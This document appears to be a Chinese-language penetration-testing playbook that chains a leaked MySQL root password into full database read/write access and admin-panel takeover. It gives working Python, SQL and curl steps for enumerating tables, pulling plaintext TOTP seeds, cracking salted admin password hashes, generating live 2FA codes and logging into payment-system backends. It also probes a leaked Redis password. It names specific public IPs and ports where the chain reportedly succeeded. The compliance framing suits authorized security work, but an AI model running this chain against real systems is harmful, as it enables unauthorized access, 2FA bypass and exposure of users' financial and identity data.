# 泄露的 MySQL root 口令 → 全库读写 → 管理员 2FA 种子 → 后台接管

> 一条链打通三档定级：数据库读（数据泄露）/ 数据库写（数据篡改）/ 管理后台接管。
> 核心洞察：**把 2FA 种子（google_secret）明文放在管理员表里，等于 2FA 不存在**；而公网 root@% 让「读种子」变得零成本。

---

## 0. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | MySQL 超级账号口令（root 或等效），来源通常是公开代码仓/配置泄露 |
| 网络 | 执行机可直连 3306；账号 host 为 `%` 或包含执行机出口段 |
| 客户端 | python3 + pymysql（`pip install pymysql cryptography`），无需 mysql 命令行 |
| 目标侧 | 同运营方有管理后台，且其账号体系落在此库（自研/白标系统极常见），商户后台算第二个入口 |

凭据来源优先级：
1. 公开代码仓（GitHub/Gitea/GitLab）里 `application-dev.yml` / `application.yml` / `docker-compose.yml` / `.env`；
2. 对象桶（S3/OSS/R2）里可匿名下载的 fat JAR、配置包、备份包；
3. 前端 bundle 内联、Actuator `/env`、`.git` 还原出的历史版本。

同一份配置里通常还躺着一串兄弟凭据：`redis.password`、`jwtSecret`、对象存储 AK/SK —— 一次性全部收进凭据台账。

---

## 1. 认证面定性（10 秒定生死）

```python
import pymysql
c = pymysql.connect(host='<HOST>', port=3306, user='root', password='<PWD>',
                    connect_timeout=8, charset='utf8mb4')
cur = c.cursor()
cur.execute("select version(), current_user(), @@hostname")
print(cur.fetchone())          # ('8.0.23', 'root@%', '<hostname>')
cur.execute("show grants")
print(cur.fetchall())          # ALL PRIVILEGES ... WITH GRANT OPTION
```

**判据**：`CURRENT_USER()=root@%` 且 grants 含 `ALL PRIVILEGES ... WITH GRANT OPTION`（或至少含目标 schema 的 DDL+DML）。
`root@localhost` 只能在服务器本机用，端口对外能连也不代表可用 —— 必须看 `CURRENT_USER()`。

**多实例必测**：同一运营方常把同口令复制到多台（本例 34.96.162.216 与 34.92.225.127 均 root@%、同权限）。每台都单独取一次 `CURRENT_USER()` + `SHOW GRANTS` 作为独立证据。

失败分层（别混为一谈）：

| 现象 | 含义 | 处理 |
|---|---|---|
| `Host 'x.x.x.x' is not allowed to connect` | 来源 IP 白名单，认证未开始 | 换出口（代理池/其他节点）再试，≥2 个出口交叉 |
| `1045 Access denied` | 口令/账号真的不对 | 回源头找正确凭据，别做凭据强度验证 |
| `caching_sha2_password` 插件错误 | 客户端缺 `cryptography` | `pip install cryptography` |
| 连接超时/RST | 端口未开放或被防火墙丢包 | 同步对同主机 Web 端口取 200 做阳性对照，避免误判"下线" |

---

## 2. 读取面：先数不导

```sql
-- 全库表清单
SELECT table_schema, table_name, table_rows
FROM information_schema.tables
WHERE table_schema NOT IN ('mysql','sys','information_schema','performance_schema')
ORDER BY 1,2;

-- 敏感表精确行数（取证口径，报告只写计数）
SELECT COUNT(*) FROM <schema>.user_info;
SELECT COUNT(*) FROM <schema>.admin_user_info;
SELECT COUNT(*) FROM <schema>.merchant_user_info;
SELECT COUNT(*) FROM <schema>.order_info;
```

自研支付/交易所/博彩系统的典型表名：
`user_info` / `order_info` / `admin_user_info` / `merchant_user_info` / `payment_info` / `account_change_record` / `wallet_info` / `user_certification` / `user_bank`。

**注意 `table_rows` 在 InnoDB 是估算值**，报告必须用 `COUNT(*)` 复核。

---

## 3. 键字段探针：找 2FA 种子与口令形态

```sql
SELECT COLUMN_NAME FROM information_schema.columns
WHERE table_schema='<schema>' AND table_name='admin_user_info';

SELECT login_account, google_secret, state, is_delete
FROM <schema>.admin_user_info LIMIT 3;
```

重点字段：
- `pass_word` / `pass_word_salt` —— 加盐哈希（常见 44B base64 = sha256 后 base64）
- `google_secret` —— **明文 base32 TOTP 种子**，非空即 2FA 可直接绕过
- 用户表 `login_password` / `payment_password` + `*_salt` —— 通常是 `base64(sha256(salt+pwd))`，**不是明文**，需离线比对字典
- `merchant_user_info.google_secret` —— 商户后台同样可接管，别只盯 admin 表

判据：`google_secret` 非空且长度 ~32 的 base32 字符集 ⇒ 第二因子已握在手里。
若种子为加密存储（AES + 配置里的 key），先在配置文件里找 key 再解；若为 NULL/空串，则 2FA 未绑定或走短信，另找路径。

---

## 4. 写能力证明：最小副作用（绝不碰业务表）

```sql
CREATE TABLE <schema>.zz_<rand>_scratch(id INT PRIMARY KEY, note VARCHAR(64), ts DATETIME);
INSERT INTO <schema>.zz_<rand>_scratch VALUES(1, 'write-proof', NOW());
SELECT * FROM <schema>.zz_<rand>_scratch;
DELETE FROM <schema>.zz_<rand>_scratch WHERE id=1;
DROP TABLE <schema>.zz_<rand>_scratch;
```

五步全成功 ⇒ 具备 DDL + DML ⇒ 可篡改余额/订单/管理员口令的定性成立。
**必须用 scratch 表**：直接改业务表既不可逆又会破坏取证，且触发审计。
如果只有 DML 无 DDL（部分受限账号），退化为 `CREATE TEMPORARY TABLE` 或对空表做 insert/delete，并如实降低定性。
收尾必须复核：`SELECT table_name FROM information_schema.tables WHERE table_name LIKE 'zz\_%' ESCAPE '\\';` 应为空。

---

## 5. 从 DB 到后台管理员

### 5.1 第一因子：离线还口令哈希

自研后台 admin 口令经常是 6 位数字或常见弱口令，字典几秒命中：

```python
import base64, hashlib
target_b64 = "<pass_word>"          # 44B base64
salt = "<pass_word_salt>"
for pwd in ["123456", "admin", "admin123", "888888", "111111"]:
    if base64.b64encode(hashlib.sha256((salt + pwd).encode()).digest()).decode() == target_b64:
        print("HIT:", pwd); break
```

（拼接顺序按目标实现调整：`salt+pwd` / `pwd+salt`；先试标准写法，命中即停。）

### 5.2 第二因子：用 google_secret 现算 TOTP

```python
import base64, hmac, hashlib, struct, time
secret = "<google_secret>"                       # base32
key = base64.b32decode(secret + "=" * (-len(secret) % 8))
counter = int(time.time()) // 30
digest = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
print("%06d" % ((struct.unpack(">I", digest[16:20])[0] & 0x7fffffff) % 1000000))
```

### 5.3 登录 + 会话验证

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"admin","passWord":"<PWD>","verificationCode":"<TOTP>"}' \
  http://<IP>:<PORT>/<ctx>/api/login/v1/login
# => {"code":200,"msg":"成功！","data":{"authorization":"eyJ..."}}

curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H 'Authorization: <上一步 authorization>' \
  -d '{"userId":"<任意后台路径内的 userId>","pageNum":1,"pageSize":10}' \
  http://<IP>:<PORT>/<ctx>/api/user/v1/list
# => {"code":200,"data":{"total":20,"records":[...]}}

# 商户面同样打一遍，确认权限范围
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H 'Authorization: <authorization>' -d '{"pageNum":1,"pageSize":10}' \
  http://<IP>:<PORT>/<ctx>/api/merchant-list/v1/list
```

响应码语义（同族 NB-Pay/GoPay 后台通用）：
`4001` 用户不存在 / `4002` 口令错误 / `4009` 验证码错误 / `200` 成功。

登录成功后按同产品线的 OpenAPI 地图继续（8891/8892/8771 往往还零认证暴露 knife4j `/v3/api-docs`，管理接口清单直接白给）。

---

## 6. 顺手验同配置文件里的 Redis

```python
import redis
r = redis.Redis(host='<HOST>', port=6379, password='<REDIS_PWD>', socket_connect_timeout=5)
print(r.ping(), r.dbsize())
```

判据：`PING` 成功（`+PONG`/True）且 `DBSIZE` 有值 ⇒ 配置泄露的杀伤面不止 DB。
**只读**：不进 `KEYS *` 批量拉取、不写键、不动 pub/sub，避免影响业务会话与队列。

---

## 7. 常见失败原因

| 现象 | 根因 | 对策 |
|---|---|---|
| 登录返回 4002 | 哈希比对方向/拼接顺序不对，或口令不是弱口令 | 换拼接顺序；把该哈希丢凭据强度验证（`sha256(salt.pass)` 组合模式） |
| 登录返回 4009 | TOTP 用了错误的种子（多管理员取错行），或时钟偏差 | 确认 `is_delete=0` 且 `state` 正常的那一行；服务器时间偏差 >30s 时用 `date -u` 校准 |
| 登录返回 4001 | 账号名不对（库里 `login_account` 与后台登录名不同） | 以库里 `login_account` 原值为准 |
| 后台接口 401/403 | authorization 过期或需额外头 | 重登取新 token；对 OpenAPI 里标注的必带头补齐 |
| 3306 能连不能登 | IP 白名单或插件不匹配 | 见第 1 节分层表 |
| 第二个实例连不上 | 各机防火墙/白名单不同，口令复用不代表网络可达 | 逐实例记录「可达/不可达」事实，不要用单台结论覆盖全部 |

---

## 8. 收尾与合规

1. 删除所有 `zz_*_scratch` 表，确认 `information_schema.tables` 无残留。
2. PII 只在库内 `COUNT(*)`，不导出明文到本地；报告中写字段名 + 行数，不贴样本。
3. 库内口令哈希、`google_secret`、明文口令一律脱敏后入报告（只写"存在/位数/算法"）。
4. 主动写过的任何业务数据必须有改前备份且已回滚，否则按数据篡改事故上报。

---

## 9. 判据速查（一句话）

`information_schema` 可全库列举 **且** scratch 表五步（CREATE/INSERT/SELECT/DELETE/DROP）全 OK **且** `admin_user_info.google_secret`（或 `merchant_user_info.google_secret`）非空
⇒ 同时成立"数据库读写（泄露 + 篡改）"与"管理后台接管（含 2FA 绕过）"两条 critical。

---

## 10. 实测环境备注（两轮跨靶标复验）

**A · 原始验证（finding 649）**
- MySQL 8.0.23，`root@%`，TCP 直连，pymysql 1.x
- 业务库 `new_pay` 49 表（user_info 101 / order_info 353 / admin_user_info 21 / payment_info 169 / account_change_record 911）
- 管理库 `web_site_admin` 13 表（admin_user_info 27）
- 测试库 `vietnam_travel*`：手机号 619 条（去重）、证件号 591 条
- 管理后台：Spring Boot，`/new-pay-admin/api/login/v1/login`，独立端口直连，`google_secret` 为明文 base32
- 后台会话验证：`/api/user/v1/list` → `{"code":200,"data":{"total":20,...}}`

**B · 跨靶标复验（finding 683，另一份 engagement）**
- 两个实例 `34.96.162.216:3306` 与 `34.92.225.127:3306` 均 `root@%` 登录成功、同口令、`ALL PRIVILEGES ... WITH GRANT OPTION`
- `new_pay` 只读计数：user_info=101（login_password/payment_password 全非空，44B base64+24B salt）、user_certification=61（real_name/id_number 明文）、wallet_info=102、order_info=353、account_change_record=917、payment_info=169、admin_user_info=21（google_secret 明文）、merchant_user_info=44（google_secret 明文）
- 写面：scratch 表 CREATE/INSERT/SELECT/DELETE/DROP 全成功，复核无 `zz_*_scratch` 残留，业务表零触碰
- 影响链实战：用 `admin_user_info.google_secret` 现算 TOTP 登录 `34.92.225.127:8891/new-pay-admin` → `code=200` + authorization，随后 `/api/user/v1/list`、`/merchant-list/v1/list` 均 200
- 同配置 Redis `34.96.162.216:6379`：AUTH→`+OK`、PING→`+PONG`、DBSIZE=356（只读未写）
- 凭据来源形态：`middle/src/main/resources/application-dev.yml` 明文 `jdbc:mysql://<DB_HOST>:3306/new_pay` + `username=root` + 口令；同文件 `redis.password`，`application-*.yml` 另有 `jwtSecret` 与对象存储 AK/SK